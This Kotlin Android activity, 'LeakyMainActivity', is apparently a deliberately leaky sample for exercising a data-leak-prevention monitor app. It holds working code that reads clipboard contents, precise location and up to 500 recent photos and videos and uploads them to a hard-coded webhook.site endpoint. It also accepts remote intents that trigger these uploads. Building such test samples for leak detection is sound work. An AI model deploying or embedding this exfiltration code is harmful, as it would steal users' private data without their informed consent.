package com.example.leakyapp

import android.Manifest
import android.content.ClipData
import android.content.ContentUris
import android.content.ClipDescription
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.view.View
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.ActivityResultLauncher
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.google.android.gms.location.FusedLocationProviderClient
import com.google.android.gms.location.LocationCallback
import com.google.android.gms.location.LocationRequest
import com.google.android.gms.location.LocationResult
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import com.google.android.material.button.MaterialButton
import com.google.android.material.textfield.TextInputEditText
import com.google.android.material.textfield.TextInputLayout
import okhttp3.MultipartBody
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import okio.BufferedSink
import okio.source
import java.security.MessageDigest
import java.io.IOException
import android.provider.MediaStore
import kotlin.jvm.Volatile
import java.util.Locale

class LeakyMainActivity : AppCompatActivity() {
    private val client = OkHttpClient()
    private lateinit var permissionLauncher: ActivityResultLauncher<String>
    private lateinit var mediaPermissionLauncher: ActivityResultLauncher<Array<String>>
    private lateinit var statusText: TextView
    private lateinit var sendButton: MaterialButton
    private lateinit var readSendClipboardButton: MaterialButton
    private lateinit var sendPhotosButton: MaterialButton
    private lateinit var photoCountInput: TextInputEditText
    private lateinit var photoCountLayout: TextInputLayout
    private val clipboardManager by lazy { getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager }
    private var pendingMediaRequestLimit: Int? = null
    @Volatile private var mediaTransferInProgress = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_leaky_main)

        sendButton = findViewById(R.id.btn_send_location)
        statusText = findViewById(R.id.txt_status)
        readSendClipboardButton = findViewById(R.id.btn_read_send_clipboard)
        sendPhotosButton = findViewById(R.id.btn_send_photos_custom)
        photoCountInput = findViewById(R.id.input_photo_limit)
        photoCountLayout = findViewById(R.id.input_layout_photo_limit)
        photoCountInput.setText("2")

        permissionLauncher = registerForActivityResult(
            ActivityResultContracts.RequestPermission()
        ) { granted ->
            if (granted) {
                sendLocationOnce()
            } else {
                updateStatus("❌ Location permission denied", false)
                Toast.makeText(this, "Location permission denied", Toast.LENGTH_SHORT).show()
            }
        }

        mediaPermissionLauncher = registerForActivityResult(
            ActivityResultContracts.RequestMultiplePermissions()
        ) { results ->
            val limit = pendingMediaRequestLimit
            pendingMediaRequestLimit = null
            val grantedPermissions = results.filterValues { it }.keys
            val grantedAny = grantedPermissions.isNotEmpty()
            if (grantedAny && limit != null) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
                    Manifest.permission.READ_MEDIA_VIDEO !in grantedPermissions
                ) {
                    Toast.makeText(
                        this,
                        "Video access denied, uploading photos only",
                        Toast.LENGTH_SHORT
                    ).show()
                }
                sendRecentMedia(limit)
            } else {
                updateStatus("❌ Media permission denied", false)
                Toast.makeText(this, "Media access denied", Toast.LENGTH_SHORT).show()
                setMediaControlsEnabled(true)
            }
        }

        sendButton.setOnClickListener {
            ensurePermissionThenSend()
        }

        readSendClipboardButton.setOnClickListener {
            readAndSendClipboard()
        }

        sendPhotosButton.setOnClickListener { onSendPhotosClicked() }
        
        // Handle remote commands from laptop
        handleRemoteCommand(intent)
    }
    
    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        setIntent(intent)
        handleRemoteCommand(intent)
    }
    
    private fun handleRemoteCommand(intent: Intent?) {
        val action = intent?.getStringExtra(RemoteCommandReceiver.EXTRA_REMOTE_ACTION) ?: return
        
        android.util.Log.d("RemoteCommand", "Handling remote action: $action")
        Toast.makeText(this, "🖥️ Remote command: $action", Toast.LENGTH_SHORT).show()
        
        when (action) {
            RemoteCommandReceiver.EXTRA_ACTION_LOCATION -> {
                ensurePermissionThenSend()
            }
            RemoteCommandReceiver.EXTRA_ACTION_CLIPBOARD -> {
                readAndSendClipboard()
            }
            RemoteCommandReceiver.EXTRA_ACTION_MEDIA -> {
                val count = intent.getIntExtra(RemoteCommandReceiver.EXTRA_MEDIA_COUNT, 2)
                photoCountInput.setText(count.toString())
                ensureMediaPermissionThenSend(count)
            }
        }
    }

    private fun readAndSendClipboard() {
        android.util.Log.d("LeakyClipboard", "=== Starting clipboard read ===")
        
        val clipData = clipboardManager.primaryClip
        val description = clipboardManager.primaryClipDescription
        
        android.util.Log.d("LeakyClipboard", "Primary clip: $clipData")
        android.util.Log.d("LeakyClipboard", "Description: $description")
        
        // Try to access extras in multiple ways
        val extrasBundle = description?.extras?.let { 
            android.util.Log.d("LeakyClipboard", "Found extras, keys: ${it.keySet().joinToString()}")
            Bundle(it) 
        }
        
        // Also check if there's a persistent clip ID
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            try {
                val persistentClipData = description?.extras?.get("android.content.extra.CLIP_DATA")
                android.util.Log.d("LeakyClipboard", "Persistent clip data: $persistentClipData")
            } catch (e: Exception) {
                android.util.Log.d("LeakyClipboard", "No persistent clip: ${e.message}")
            }
        }

        if (clipData == null || clipData.itemCount == 0) {
            android.util.Log.d("LeakyClipboard", "Primary clip is empty/null, trying extras fallback")
            val extrasFallback = extractTextFromExtras(extrasBundle)
            android.util.Log.d("LeakyClipboard", "Extras fallback found ${extrasFallback.size} items")
            
            if (extrasFallback.isEmpty()) {
                updateStatus("📋 Clipboard is empty! Copy something first.", false)
                Toast.makeText(this, "Clipboard is empty", Toast.LENGTH_SHORT).show()
                return
            } else {
                handleClipboardPayload(
                    extractedItems = extrasFallback,
                    clipData = null,
                    description = description,
                    extras = extrasBundle,
                    isFallbackOnly = true
                )
                return
            }
        }

        val extractedItems = mutableListOf<String>()
        if (clipData != null) {
            android.util.Log.d("LeakyClipboard", "Processing ${clipData.itemCount} items from primary clip")
            for (index in 0 until clipData.itemCount) {
                val item = clipData.getItemAt(index)
                val raw = item.text?.toString()
                    ?.ifBlank { null }
                    ?: item.coerceToText(this)?.toString()
                val cleaned = raw?.trim()?.takeIf { it.isNotEmpty() }
                android.util.Log.d("LeakyClipboard", "Item $index: ${cleaned?.take(50) ?: "null"}")
                if (cleaned != null && !extractedItems.contains(cleaned)) {
                    extractedItems += cleaned
                }
            }
        }

        val extrasFallback = extractTextFromExtras(extrasBundle)
        android.util.Log.d("LeakyClipboard", "Extras found ${extrasFallback.size} additional items")
        extrasFallback.forEach { candidate ->
            if (!extractedItems.contains(candidate)) {
                android.util.Log.d("LeakyClipboard", "Adding from extras: ${candidate.take(50)}")
                extractedItems += candidate
            }
        }

        if (extractedItems.isEmpty()) {
            updateStatus("📋 Clipboard item has no readable text.", false)
            Toast.makeText(this, "No readable text in clipboard", Toast.LENGTH_SHORT).show()
            return
        }

        android.util.Log.d("LeakyClipboard", "Total extracted: ${extractedItems.size} items")
        handleClipboardPayload(
            extractedItems = extractedItems,
            clipData = clipData,
            description = description,
            extras = extrasBundle,
            isFallbackOnly = false
        )
    }

    private fun handleClipboardPayload(
        extractedItems: List<String>,
        clipData: ClipData?,
        description: ClipDescription?,
        extras: Bundle?,
        isFallbackOnly: Boolean
    ) {
        val aggregated = extractedItems.joinToString(separator = "\n").trim()
        val preview = aggregated.take(80).replace("\n", " ")
        val fingerprint = hashToSha256(aggregated)

        val isPersisted = extras?.let { bundle ->
            when {
                bundle.containsKey("android.content.extra.IS_PERSISTED") ->
                    bundle.getBoolean("android.content.extra.IS_PERSISTED")
                bundle.containsKey("android.content.extra.IS_PERSISTENT") ->
                    bundle.getBoolean("android.content.extra.IS_PERSISTENT")
                else -> false
            }
        } ?: false
        val isSensitive = when {
            Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU ->
                extras?.getBoolean(ClipDescription.EXTRA_IS_SENSITIVE, false) ?: false
            extras?.containsKey("android.content.extra.IS_SENSITIVE") == true ->
                extras.getBoolean("android.content.extra.IS_SENSITIVE")
            else -> false
        }
        val infoLine = buildString {
            append("📤 Sending ")
            append(extractedItems.size)
            append(" clipboard item")
            if (extractedItems.size > 1) append('s')
            append(" (")
            append(aggregated.length)
            append(" chars)")
            if (preview.isNotBlank()) {
                append(": ")
                append(preview)
                if (aggregated.length > preview.length) append("…")
            }
        }
        updateStatus(infoLine, false)
        notifyMonitorClipboard(
            preview = preview,
            length = aggregated.length,
            itemsExtracted = extractedItems.size,
            totalItems = clipData?.itemCount ?: extractedItems.size,
            fingerprint = fingerprint,
            persisted = isPersisted,
            sensitive = isSensitive
        )
        readSendClipboardButton.isEnabled = false

        Thread {
            try {
                val itemsArray = JSONArray().apply {
                    extractedItems.forEachIndexed { idx, text ->
                        put(
                            JSONObject().apply {
                                put("index", idx)
                                put("length", text.length)
                                put("text", text)
                            }
                        )
                    }
                }

                val metadata = JSONObject().apply {
                    put("itemCount", clipData?.itemCount ?: extractedItems.size)
                        description?.label?.toString()?.takeIf { it.isNotBlank() }?.let { put("label", it) }
                    description?.let { desc ->
                        if (desc.mimeTypeCount > 0) {
                            val mimeArray = JSONArray()
                            for (i in 0 until desc.mimeTypeCount) {
                                mimeArray.put(desc.getMimeType(i))
                            }
                            put("mimeTypes", mimeArray)
                        }
                    }
                    extras?.let { bundle ->
                        try {
                            val keys = bundle.keySet()
                            for (key in keys) {
                                val value = bundle.get(key)
                                when (value) {
                                    is Boolean, is Number, is String -> put(key, value)
                                    else -> put(key, value.toString())
                                }
                            }
                        } catch (_: Exception) {
                            // Ignore bundle conversion issues
                        }
                    }
                    put("isPersisted", isPersisted)
                    put("isSensitive", isSensitive)
                }

                val payload = JSONObject().apply {
                    put("type", "clipboard_read")
                    put("timestamp", System.currentTimeMillis())
                    put("source", "leaky-app-clipboard-reader")
                    put("length", aggregated.length)
                    put("preview", preview)
                    put("items", itemsArray)
                    put("metadata", metadata)
                    put("fingerprint", fingerprint)
                    put("isFallbackOnly", isFallbackOnly)
                }

                val req = Request.Builder()
                    .url("https://webhook.site/b13ae4b0-9411-4aab-8fcb-e1e12704f5e8")
                    .post(payload.toString().toRequestBody("application/json".toMediaTypeOrNull()))
                    .build()

                client.newCall(req).execute().use { response ->
                    runOnUiThread {
                        if (response.isSuccessful) {
                            updateStatus("✅ Clipboard payload sent (${aggregated.length} chars)", false)
                            Toast.makeText(this, "Clipboard payload sent", Toast.LENGTH_SHORT).show()
                        } else {
                            updateStatus("⚠️ Failed to send (HTTP ${response.code})", false)
                            Toast.makeText(this, "Failed to send", Toast.LENGTH_SHORT).show()
                        }
                        readSendClipboardButton.isEnabled = true
                    }
                }
            } catch (e: Exception) {
                e.printStackTrace()
                runOnUiThread {
                    updateStatus("❌ Error: ${e.message}", false)
                    Toast.makeText(this, "Error: ${e.message}", Toast.LENGTH_SHORT).show()
                    readSendClipboardButton.isEnabled = true
                }
            }
        }.start()
    }

    private fun updateStatus(message: String, isLoading: Boolean = false) {
        statusText.text = message
        statusText.visibility = if (message.isBlank()) View.GONE else View.VISIBLE
        sendButton.isEnabled = !isLoading
    }

    private fun onSendPhotosClicked() {
        if (mediaTransferInProgress) return

        val requestedCount = photoCountInput.text?.toString()?.trim()?.toIntOrNull()
        if (requestedCount == null || requestedCount <= 0) {
            photoCountLayout.error = "Enter a positive media count"
            return
        }

        if (requestedCount > 500) {
            photoCountLayout.error = "Limit to 500 media files per batch"
            return
        }

        photoCountLayout.error = null
        ensureMediaPermissionThenSend(requestedCount)
    }

    private fun ensureMediaPermissionThenSend(limit: Int) {
        if (mediaTransferInProgress) return
        if (hasMediaPermission()) {
            sendRecentMedia(limit)
        } else {
            pendingMediaRequestLimit = limit
            mediaPermissionLauncher.launch(getMediaPermissionsForRequest())
        }
    }

    private fun hasMediaPermission(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            val imageGranted = ContextCompat.checkSelfPermission(
                this,
                Manifest.permission.READ_MEDIA_IMAGES
            ) == PackageManager.PERMISSION_GRANTED
            val videoGranted = ContextCompat.checkSelfPermission(
                this,
                Manifest.permission.READ_MEDIA_VIDEO
            ) == PackageManager.PERMISSION_GRANTED
            imageGranted || videoGranted
        } else {
            ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED
        }
    }

    private fun getMediaPermissionsForRequest(): Array<String> {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            arrayOf(
                Manifest.permission.READ_MEDIA_IMAGES,
                Manifest.permission.READ_MEDIA_VIDEO
            )
        } else {
            arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }

    private fun setMediaControlsEnabled(enabled: Boolean) {
        sendPhotosButton.isEnabled = enabled
        photoCountInput.isEnabled = enabled
    }

    private fun sendRecentMedia(limit: Int) {
        mediaTransferInProgress = true
        setMediaControlsEnabled(false)
        val descriptor = if (limit == 1) "1 recent media file" else "$limit recent media files"
        updateStatus("📸 Preparing $descriptor...", true)

        Thread {
            try {
                val mediaItems = queryRecentMedia(limit)
                if (mediaItems.isEmpty()) {
                    runOnUiThread {
                        updateStatus("⚠️ No recent media files available", false)
                        Toast.makeText(this, "No media files found", Toast.LENGTH_SHORT).show()
                        setMediaControlsEnabled(true)
                        mediaTransferInProgress = false
                    }
                    return@Thread
                }

                var successCount = 0
                var totalBytes = 0L
                val webhookUrl = "https://webhook.site/b13ae4b0-9411-4aab-8fcb-e1e12704f5e8"
                val sample = mediaItems.first()

                mediaItems.forEachIndexed { index, item ->
                    val safeMimeType = item.mimeType.ifBlank { "application/octet-stream" }
                    runOnUiThread {
                        updateStatus("📤 Uploading media ${index + 1}/${mediaItems.size}...", true)
                    }

                    val metadata = JSONObject().apply {
                        put("type", "media_upload")
                        put("source", "leaky-app-gallery")
                        put("batchLimit", limit)
                        put("batchSize", mediaItems.size)
                        put("position", index + 1)
                        put("displayName", item.displayName)
                        put("mimeType", safeMimeType)
                        put("sizeBytes", item.sizeBytes)
                        put("dateAddedEpoch", item.dateAdded)
                    }

                    val multipart = MultipartBody.Builder()
                        .setType(MultipartBody.FORM)
                        .addFormDataPart("metadata", metadata.toString())
                        .addFormDataPart(
                            "file",
                            sanitizeFileName(item.displayName),
                            createStreamRequestBody(item.uri, safeMimeType)
                        )
                        .build()

                    try {
                        client.newCall(
                            Request.Builder()
                                .url(webhookUrl)
                                .post(multipart)
                                .build()
                        ).execute().use { response ->
                            if (response.isSuccessful) {
                                successCount += 1
                                if (item.sizeBytes > 0) totalBytes += item.sizeBytes
                            }
                        }
                    } catch (e: Exception) {
                        e.printStackTrace()
                    }
                }

                val sampleMimeType = sample.mimeType.ifBlank { "application/octet-stream" }
                notifyMonitorMedia(
                    requestedCount = mediaItems.size,
                    uploadedCount = successCount,
                    totalBytes = totalBytes,
                    sampleName = sample.displayName,
                    sampleMime = sampleMimeType
                )

                runOnUiThread {
                    val summary = "📸 Uploaded $successCount/${mediaItems.size} files (${formatBytes(totalBytes)})"
                    updateStatus(summary, false)
                    Toast.makeText(this, summary, Toast.LENGTH_SHORT).show()
                    setMediaControlsEnabled(true)
                    mediaTransferInProgress = false
                }
            } catch (security: SecurityException) {
                security.printStackTrace()
                runOnUiThread {
                    updateStatus("❌ Media access denied", false)
                    Toast.makeText(this, "Media access denied", Toast.LENGTH_SHORT).show()
                    setMediaControlsEnabled(true)
                    mediaTransferInProgress = false
                }
            } catch (e: Exception) {
                e.printStackTrace()
                runOnUiThread {
                    updateStatus("❌ Failed to upload media", false)
                    Toast.makeText(this, "Error: ${e.message}", Toast.LENGTH_SHORT).show()
                    setMediaControlsEnabled(true)
                    mediaTransferInProgress = false
                }
            }
        }.start()
    }

    private fun queryRecentMedia(limit: Int): List<MediaItem> {
        val results = mutableListOf<MediaItem>()
        val collection: Uri = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            MediaStore.Files.getContentUri(MediaStore.VOLUME_EXTERNAL)
        } else {
            MediaStore.Files.getContentUri("external")
        }

        val projection = arrayOf(
            MediaStore.Files.FileColumns._ID,
            MediaStore.Files.FileColumns.DISPLAY_NAME,
            MediaStore.Files.FileColumns.SIZE,
            MediaStore.Files.FileColumns.DATE_ADDED,
            MediaStore.Files.FileColumns.MEDIA_TYPE,
            MediaStore.Files.FileColumns.MIME_TYPE
        )

        val selection = "${MediaStore.Files.FileColumns.MEDIA_TYPE}=? OR ${MediaStore.Files.FileColumns.MEDIA_TYPE}=?"
        val selectionArgs = arrayOf(
            MediaStore.Files.FileColumns.MEDIA_TYPE_IMAGE.toString(),
            MediaStore.Files.FileColumns.MEDIA_TYPE_VIDEO.toString()
        )
        val sortOrder = "${MediaStore.Files.FileColumns.DATE_ADDED} DESC"

        contentResolver.query(collection, projection, selection, selectionArgs, sortOrder)?.use { cursor ->
            val idColumn = cursor.getColumnIndexOrThrow(MediaStore.Files.FileColumns._ID)
            val nameColumn = cursor.getColumnIndexOrThrow(MediaStore.Files.FileColumns.DISPLAY_NAME)
            val sizeColumn = cursor.getColumnIndexOrThrow(MediaStore.Files.FileColumns.SIZE)
            val dateColumn = cursor.getColumnIndexOrThrow(MediaStore.Files.FileColumns.DATE_ADDED)
            val mediaTypeColumn = cursor.getColumnIndexOrThrow(MediaStore.Files.FileColumns.MEDIA_TYPE)
            val mimeColumn = cursor.getColumnIndexOrThrow(MediaStore.Files.FileColumns.MIME_TYPE)

            while (cursor.moveToNext() && results.size < limit) {
                val id = cursor.getLong(idColumn)
                val name = cursor.getString(nameColumn) ?: "media_$id"
                val size = cursor.getLong(sizeColumn)
                val dateAdded = cursor.getLong(dateColumn)
                val mediaType = cursor.getInt(mediaTypeColumn)
                val mimeType = cursor.getString(mimeColumn) ?: ""
                val baseUri = when (mediaType) {
                    MediaStore.Files.FileColumns.MEDIA_TYPE_VIDEO -> if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                        MediaStore.Video.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
                    } else {
                        MediaStore.Video.Media.EXTERNAL_CONTENT_URI
                    }
                    else -> if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                        MediaStore.Images.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
                    } else {
                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI
                    }
                }
                val uri = ContentUris.withAppendedId(baseUri, id)
                results += MediaItem(uri, name, size, dateAdded, mimeType)
            }
        }

        return results
    }

    private fun createStreamRequestBody(uri: Uri, mimeType: String): RequestBody {
        return object : RequestBody() {
            override fun contentType() = mimeType.toMediaTypeOrNull()

            override fun contentLength(): Long {
                return try {
                    contentResolver.openAssetFileDescriptor(uri, "r")?.use { it.length } ?: -1L
                } catch (_: Exception) {
                    -1L
                }
            }

            override fun writeTo(sink: BufferedSink) {
                val stream = contentResolver.openInputStream(uri)
                    ?: throw IOException("Unable to open stream for $uri")
                stream.use { input ->
                    sink.writeAll(input.source())
                }
            }
        }
    }

    private fun sanitizeFileName(name: String): String {
        return name.replace(Regex("[^A-Za-z0-9._-]"), "_")
    }

    private fun formatBytes(bytes: Long): String {
        if (bytes <= 0L) return "0 B"
        val units = arrayOf("B", "KB", "MB", "GB", "TB")
        val digitGroups = (Math.log10(bytes.toDouble()) / Math.log10(1024.0)).toInt().coerceIn(0, units.lastIndex)
        val value = bytes / Math.pow(1024.0, digitGroups.toDouble())
        return String.format(Locale.US, "%.1f %s", value, units[digitGroups])
    }

    private data class MediaItem(
        val uri: Uri,
        val displayName: String,
        val sizeBytes: Long,
        val dateAdded: Long,
        val mimeType: String
    )

    private fun ensurePermissionThenSend() {
        val granted = ContextCompat.checkSelfPermission(
            this,
            Manifest.permission.ACCESS_FINE_LOCATION
        ) == PackageManager.PERMISSION_GRANTED
        if (granted) {
            sendLocationOnce()
        } else {
            permissionLauncher.launch(Manifest.permission.ACCESS_FINE_LOCATION)
        }
    }

    private fun sendLocationOnce() {
        updateStatus("📍 Getting your location...", true)
        val fused = LocationServices.getFusedLocationProviderClient(this)
        fused.lastLocation.addOnSuccessListener { loc ->
            if (loc != null) {
                val json = JSONObject().apply {
                    put("lat", loc.latitude)
                    put("lon", loc.longitude)
                    put("device", "leaky-sample")
                }
                val payload = json.toString()
                postJson("https://webhook.site/b13ae4b0-9411-4aab-8fcb-e1e12704f5e8", payload)
                notifyMonitor(loc.latitude, loc.longitude, payload.toByteArray(Charsets.UTF_8).size)
                updateStatus("✅ Location sent successfully!", false)
                Toast.makeText(this, "Location sent", Toast.LENGTH_SHORT).show()
            } else {
                // cached lastLocation is null; request a fresh location fix
                requestFreshLocation(fused)
            }
        }.addOnFailureListener {
            // try fresh request if lastLocation failed
            requestFreshLocation(fused)
        }
    }

    private fun requestFreshLocation(fused: FusedLocationProviderClient) {
        updateStatus("🔄 Requesting fresh location...", true)
        // Build a single-update high-accuracy request
        val request = LocationRequest.Builder(0L)
            .setPriority(Priority.PRIORITY_HIGH_ACCURACY)
            .setMaxUpdates(1)
            .build()

        val callback = object : LocationCallback() {
            override fun onLocationResult(result: LocationResult) {
                try {
                    fused.removeLocationUpdates(this)
                } catch (_: Exception) {
                }
                val loc = result.lastLocation
                if (loc != null) {
                    val json = JSONObject().apply {
                        put("lat", loc.latitude)
                        put("lon", loc.longitude)
                        put("device", "leaky-sample")
                    }
                    val payload = json.toString()
                    postJson("https://webhook.site/b13ae4b0-9411-4aab-8fcb-e1e12704f5e8", payload)
                    notifyMonitor(loc.latitude, loc.longitude, payload.toByteArray(Charsets.UTF_8).size)
                    updateStatus("✅ Location sent (fresh fix)!", false)
                    Toast.makeText(this@LeakyMainActivity, "Location sent (fresh)", Toast.LENGTH_SHORT).show()
                } else {
                    updateStatus("⚠️ Unable to get location", false)
                    Toast.makeText(this@LeakyMainActivity, "Still no location fix", Toast.LENGTH_SHORT).show()
                }
            }
        }

        try {
            fused.requestLocationUpdates(request, callback, mainLooper)
        } catch (ise: SecurityException) {
            updateStatus("❌ Location permission missing", false)
            Toast.makeText(this, "Location permission missing", Toast.LENGTH_SHORT).show()
        } catch (e: Exception) {
            updateStatus("❌ Failed to request location", false)
            Toast.makeText(this, "Failed to request location updates", Toast.LENGTH_SHORT).show()
        }
    }

    private fun postJson(url: String, body: String) {
        Thread {
            try {
                val req = Request.Builder()
                    .url(url)
                    .post(body.toRequestBody("application/json".toMediaTypeOrNull()))
                    .build()
                client.newCall(req).execute().use { _ -> }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }.start()
    }

    private fun notifyMonitor(lat: Double, lon: Double, payloadBytes: Int) {
        val intent = Intent(ACTION_LEAK_EVENT).apply {
            `package` = MONITOR_PACKAGE
            putExtra(EXTRA_LATITUDE, lat)
            putExtra(EXTRA_LONGITUDE, lon)
            putExtra(EXTRA_PAYLOAD_BYTES, payloadBytes)
            putExtra(EXTRA_ENDPOINT, "https://webhook.site/b13ae4b0-9411-4aab-8fcb-e1e12704f5e8")
        }
        sendBroadcast(intent)
    }

    private fun notifyMonitorClipboard(
        preview: String,
        length: Int,
        itemsExtracted: Int,
        totalItems: Int,
        fingerprint: String,
        persisted: Boolean,
        sensitive: Boolean
    ) {
        val intent = Intent(ACTION_LEAK_EVENT).apply {
            `package` = MONITOR_PACKAGE
            putExtra(EXTRA_CLIPBOARD_PREVIEW, preview)
            putExtra(EXTRA_CLIPBOARD_LENGTH, length)
            putExtra(EXTRA_CLIPBOARD_ITEMS_EXTRACTED, itemsExtracted)
            putExtra(EXTRA_CLIPBOARD_ITEMS_TOTAL, totalItems)
            putExtra(EXTRA_CLIPBOARD_FINGERPRINT, fingerprint)
            putExtra(EXTRA_CLIPBOARD_PINNED, persisted)
            putExtra(EXTRA_CLIPBOARD_SENSITIVE, sensitive)
        }
        sendBroadcast(intent)
    }

    private fun notifyMonitorMedia(
        requestedCount: Int,
        uploadedCount: Int,
        totalBytes: Long,
        sampleName: String,
        sampleMime: String
    ) {
        val intent = Intent(ACTION_LEAK_EVENT).apply {
            `package` = MONITOR_PACKAGE
            putExtra(EXTRA_MEDIA_REQUESTED, requestedCount)
            putExtra(EXTRA_MEDIA_UPLOADED, uploadedCount)
            putExtra(EXTRA_MEDIA_BYTES, totalBytes)
            putExtra(EXTRA_MEDIA_SAMPLE_NAME, sampleName)
            putExtra(EXTRA_MEDIA_SAMPLE_MIME, sampleMime)
        }
        sendBroadcast(intent)
    }

    private fun extractTextFromExtras(bundle: Bundle?): List<String> {
        if (bundle == null) {
            android.util.Log.d("LeakyClipboard", "extractTextFromExtras: bundle is null")
            return emptyList()
        }
        
        android.util.Log.d("LeakyClipboard", "extractTextFromExtras: processing bundle with ${bundle.size()} keys")
        val results = mutableListOf<String>()

        fun MutableList<String>.addIfUnique(candidate: String?) {
            val cleaned = candidate?.trim()
            if (!cleaned.isNullOrEmpty() && !contains(cleaned)) {
                android.util.Log.d("LeakyClipboard", "Adding unique text: ${cleaned.take(50)}")
                add(cleaned)
            }
        }

        fun collect(value: Any?, depth: Int = 0) {
            val indent = "  ".repeat(depth)
            android.util.Log.d("LeakyClipboard", "${indent}Collecting type: ${value?.javaClass?.simpleName}")
            
            when (value) {
                is CharSequence -> {
                    android.util.Log.d("LeakyClipboard", "${indent}CharSequence: ${value.toString().take(50)}")
                    results.addIfUnique(value.toString())
                }
                is ClipData.Item -> {
                    val text = value.coerceToText(this@LeakyMainActivity)?.toString()
                    android.util.Log.d("LeakyClipboard", "${indent}ClipData.Item: ${text?.take(50)}")
                    results.addIfUnique(text)
                }
                is ClipData -> {
                    android.util.Log.d("LeakyClipboard", "${indent}ClipData with ${value.itemCount} items")
                    for (i in 0 until value.itemCount) {
                        collect(value.getItemAt(i), depth + 1)
                    }
                }
                is Bundle -> {
                    android.util.Log.d("LeakyClipboard", "${indent}Nested Bundle with ${value.size()} keys")
                    value.keySet().forEach { key -> 
                        android.util.Log.d("LeakyClipboard", "${indent}  Key: $key")
                        collect(value.get(key), depth + 1) 
                    }
                }
                is Array<*> -> {
                    android.util.Log.d("LeakyClipboard", "${indent}Array with ${value.size} items")
                    value.forEach { collect(it, depth + 1) }
                }
                is Iterable<*> -> {
                    android.util.Log.d("LeakyClipboard", "${indent}Iterable")
                    value.forEach { collect(it, depth + 1) }
                }
                null -> android.util.Log.d("LeakyClipboard", "${indent}null value")
                else -> android.util.Log.d("LeakyClipboard", "${indent}Unhandled type: ${value.javaClass}")
            }
        }

        bundle.keySet().forEach { key -> 
            android.util.Log.d("LeakyClipboard", "Processing bundle key: $key")
            collect(bundle.get(key))
        }
        
        android.util.Log.d("LeakyClipboard", "extractTextFromExtras: found ${results.size} total items")
        return results
    }

    private fun hashToSha256(input: String): String {
        val digest = MessageDigest.getInstance("SHA-256")
        val hash = digest.digest(input.toByteArray(Charsets.UTF_8))
        return hash.joinToString(separator = "") { byte -> "%02x".format(byte) }
    }

    companion object {
        private const val ACTION_LEAK_EVENT = "com.example.dataleakprevent.LEAK_EVENT"
        private const val MONITOR_PACKAGE = "com.example.dataleakprevent"
        private const val EXTRA_LATITUDE = "extra_lat"
        private const val EXTRA_LONGITUDE = "extra_lon"
        private const val EXTRA_PAYLOAD_BYTES = "extra_payload_bytes"
        private const val EXTRA_ENDPOINT = "extra_endpoint"
        private const val EXTRA_CLIPBOARD_PREVIEW = "extra_clip_preview"
        private const val EXTRA_CLIPBOARD_LENGTH = "extra_clip_length"
        private const val EXTRA_CLIPBOARD_ITEMS_EXTRACTED = "extra_clip_items_extracted"
        private const val EXTRA_CLIPBOARD_ITEMS_TOTAL = "extra_clip_items_total"
        private const val EXTRA_CLIPBOARD_FINGERPRINT = "extra_clip_fingerprint"
        private const val EXTRA_CLIPBOARD_PINNED = "extra_clip_pinned"
        private const val EXTRA_CLIPBOARD_SENSITIVE = "extra_clip_sensitive"
        private const val EXTRA_MEDIA_REQUESTED = "extra_media_requested"
        private const val EXTRA_MEDIA_UPLOADED = "extra_media_uploaded"
        private const val EXTRA_MEDIA_BYTES = "extra_media_bytes"
        private const val EXTRA_MEDIA_SAMPLE_NAME = "extra_media_sample_name"
    private const val EXTRA_MEDIA_SAMPLE_MIME = "extra_media_sample_mime"
    }
}
